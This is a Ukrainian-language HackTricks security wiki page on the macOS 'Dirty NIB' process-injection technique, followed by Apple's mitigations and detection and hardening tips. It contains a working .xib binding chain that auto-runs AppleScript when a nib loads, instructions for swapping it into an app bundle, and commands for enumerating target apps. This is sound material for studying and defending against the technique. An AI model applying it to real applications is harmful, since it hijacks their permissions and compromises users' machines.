# <span class="translation-source-anchor" id="macos-dirty-nib"></span>Брудний NIB macOS

{{#include ../../../banners/hacktricks-training.md}}

Брудний NIB — це зловживання файлами Interface Builder (.xib/.nib) у підписаному пакеті програми macOS для виконання логіки, контрольованої зловмисником, у цільовому процесі, що дає змогу успадкувати його права та дозволи TCC. Цю техніку вперше задокументував xpn (MDSec), а згодом її узагальнила та значно розширила команда Sector7, яка також описала засоби захисту Apple у macOS 13 Ventura та macOS 14 Sonoma.<sup>[[1]](#references)[[2]](#references)</sup> Довідкову інформацію та детальний аналіз див. у посиланнях наприкінці.

> Коротко
> • До macOS 13 Ventura: заміна MainMenu.nib у пакеті (або іншого nib, який завантажується під час запуску) могла надійно забезпечити впровадження в процес і часто — підвищення привілеїв.  
> • Починаючи з macOS 13 (Ventura), а в macOS 14 (Sonoma) — із вдосконаленнями: поглиблена перевірка під час першого запуску, захист пакета, обмеження запуску (Launch Constraints) і новий дозвіл TCC «Керування програмами» значною мірою запобігають зміні nib після запуску сторонніми програмами. Атаки все ще можуть бути можливими в окремих випадках (наприклад, інструменти того самого розробника змінюють його власні програми або користувач надає терміналам дозвіл «Керування програмами» чи «Повний доступ до диска»).

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>Що таке файли NIB/XIB

Файли nib (скорочення від NeXT Interface Builder) — це серіалізовані графи об’єктів інтерфейсу користувача, які використовують програми AppKit. У сучасному Xcode редаговані XML-файли .xib компілюються у .nib під час збирання. Типова програма завантажує основний інтерфейс за допомогою `NSApplicationMain()`, яка зчитує ключ `NSMainNibFile` з Info.plist програми та створює граф об’єктів під час виконання.

Ключові моменти, що уможливлюють атаку:
- Завантаження NIB створює екземпляри довільних класів Objective‑C, не вимагаючи від них відповідності NSSecureCoding (завантажувач nib від Apple використовує `init`/`initWithFrame:`, якщо `initWithCoder:` недоступний).
- За допомогою Cocoa Bindings можна зловживати викликами методів під час створення екземплярів nib, зокрема ланцюжками викликів, для яких не потрібна взаємодія з користувачем.


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>Процес впровадження брудного NIB (погляд зловмисника)

Класичний сценарій до Ventura:
1) Створіть шкідливий .xib
- Додайте об’єкт `NSAppleScript` (або інші класи-«гаджети», як-от `NSTask`).
- Додайте `NSTextField`, у заголовку якого міститься корисне навантаження (наприклад, AppleScript або аргументи командного рядка).
- Додайте один або кілька об’єктів `NSMenuItem` і налаштуйте через прив’язки виклики методів цільового об’єкта.

2) Автоматичний запуск без клацань користувача
- Використайте прив’язки, щоб задати ціль і селектор пункту меню, а потім викликати приватний метод `_corePerformAction`, щоб дія виконувалася автоматично під час завантаження nib. Завдяки цьому користувачеві не потрібно натискати кнопку.

Мінімальний приклад ланцюжка автоматичного запуску у .xib (для наочності скорочено):
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
Це забезпечує виконання довільного AppleScript у цільовому процесі під час завантаження nib.<sup>[[1]](#references)</sup> Розширені ланцюжки можуть:
- Створюйте екземпляри довільних класів AppKit (наприклад, `NSTask`) і викликайте методи без аргументів, як-от `-launch`.
- Викликайте довільні селектори з об’єктними аргументами за допомогою описаного вище трюку з прив’язуванням.
- Завантажте AppleScriptObjC.framework, щоб забезпечити взаємодію з Objective‑C і навіть викликати вибрані API C.
- У старіших системах, де ще є Python.framework, забезпечте взаємодію з Python, а потім використовуйте `ctypes` для виклику довільних функцій C (дослідження Sector7).<sup>[[2]](#references)</sup>

3) Замініть nib-файл програми
- Скопіюйте target.app у доступне для запису розташування, замініть, наприклад, `Contents/Resources/MainMenu.nib` на шкідливий nib-файл і запустіть target.app. До Ventura після одноразової перевірки Gatekeeper під час наступних запусків виконувалася лише поверхнева перевірка підпису, тому ресурси, що не є виконуваними (як-от .nib), повторно не перевірялися.

Приклад корисного навантаження AppleScript для видимого тесту:
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>Сучасні засоби захисту macOS (Ventura/Monterey/Sonoma/Sequoia)

Apple запровадила кілька системних засобів пом’якшення, які значно знижують можливість використання Dirty NIB у сучасній macOS:<sup>[[2]](#references)</sup>
- Поглиблена перевірка під час першого запуску та захист пакета (macOS 13 Ventura)
  - Під час першого запуску будь-якої програми (з карантином чи без нього) поглиблена перевірка підпису охоплює всі ресурси пакета. Після цього пакет стає захищеним: змінювати його вміст можуть лише програми того самого розробника (або ті, яким це явно дозволила сама програма). Щоб записувати дані в пакет іншої програми, іншим програмам потрібен новий дозвіл TCC «Керування програмами».
- Обмеження запуску (macOS 13 Ventura)
  - Системні програми та програми, що входять до складу Apple, не можна скопіювати в інше місце й запустити; це унеможливлює підхід «скопіювати в /tmp, змінити, запустити» для програм ОС.
- Удосконалення в macOS 14 Sonoma
  - Apple посилила захист керування програмами й усунула відомі способи обходу (наприклад, CVE‑2023‑40450), на які вказала Sector7. Python.framework було видалено раніше (у macOS 12.3), що перервало деякі ланцюжки підвищення привілеїв.
- Зміни Gatekeeper і карантину
  - Докладніше про Gatekeeper, походження програм і зміни перевірки, що вплинули на цю техніку, див. на сторінці, на яку наведено посилання нижче.

> Практичні наслідки
> • У Ventura+ зазвичай неможливо змінити .nib-файл сторонньої програми, якщо ваш процес не має дозволу «Керування програмами» або не підписаний тим самим Team ID, що й цільова програма (наприклад, інструменти розробника).  
> • Надання оболонкам/терміналам дозволу «Керування програмами» або «Повний доступ до диска» фактично знову відкриває цю поверхню атаки для всього, що може виконувати код у контексті цього термінала.


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>Як подолати обмеження запуску

Починаючи з Ventura, обмеження запуску блокують запуск багатьох програм Apple з нестандартних розташувань. Якщо ви покладалися на робочі процеси до Ventura, наприклад копіювали програму Apple у тимчасову теку, змінювали `MainMenu.nib` і запускали її, майте на увазі: у версіях >= 13.0 це не спрацює.


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>Перелік цільових програм і nib-файлів (корисно для досліджень і застарілих систем)

- Знайдіть програми, інтерфейс яких побудовано на nib-файлах:
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- Знайдіть потенційні ресурси nib у пакеті програми:
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- Ретельно перевірте цифрові підписи коду (перевірка завершиться помилкою, якщо ви змінювали ресурси й не підписали їх повторно):
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> Примітка: у сучасних версіях macOS під час спроби записати дані в пакет іншої програми без належної авторизації доступ також заблокують захист пакета та TCC.


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>Поради щодо виявлення та цифрової криміналістики й реагування на інциденти (DFIR)

- Моніторинг цілісності файлів у ресурсах пакета програми
  - Відстежуйте зміни mtime/ctime для `Contents/Resources/*.nib` та інших невиконуваних ресурсів у встановлених програмах.
- Уніфіковані журнали та поведінка процесів
  - Відстежуйте неочікуване виконання AppleScript у програмах із графічним інтерфейсом, а також процеси, що завантажують AppleScriptObjC або Python.framework. Наприклад:
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- Проактивні перевірки
  - Періодично виконуйте `codesign --verify --deep` для важливих програм, щоб упевнитися, що їхні ресурси не пошкоджено.
- Контекст привілеїв
  - Перевірте, хто або що має дозвіл TCC «Керування програмами» чи повний доступ до диска (особливо термінали й агенти керування). Вилучення цих дозволів у командних оболонок загального призначення унеможливлює легке повторне ввімкнення втручання на кшталт Dirty NIB.


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>Посилення захисту (для розробників і фахівців із безпеки)

- Надавайте перевагу програмно створюваному інтерфейсу або обмежуйте вміст, що створюється з nib-файлів. Не включайте до графів nib потужні класи (наприклад, `NSTask`) і уникайте прив’язок, які опосередковано викликають селектори для довільних об’єктів.
- Використовуйте посилений режим виконання з перевіркою бібліотек (Library Validation), який уже є стандартом для сучасних програм. Сам по собі він не запобігає впровадженню nib, але блокує просте завантаження нативного коду, змушуючи зловмисників обмежуватися сценаріями.
- Не запитуйте широких дозволів на керування програмами й не покладайтеся на них у засобах загального призначення. Якщо MDM потрібен дозвіл на керування програмами, відокремте цей контекст від командних оболонок, якими керують користувачі.
- Регулярно перевіряйте цілісність пакета своєї програми та налаштуйте механізми оновлення так, щоб вони відновлювали ресурси пакета.


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>Читайте також у HackTricks

Дізнайтеся більше про Gatekeeper, карантин і зміни даних про походження файлів, які впливають на цю техніку:

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [xpn – DirtyNIB (оригінальний опис із прикладом Pages)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – Візуалізація впровадження коду в процеси: експлуатація всіх програм macOS за допомогою nib-файлів (5 квітня 2024 року)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
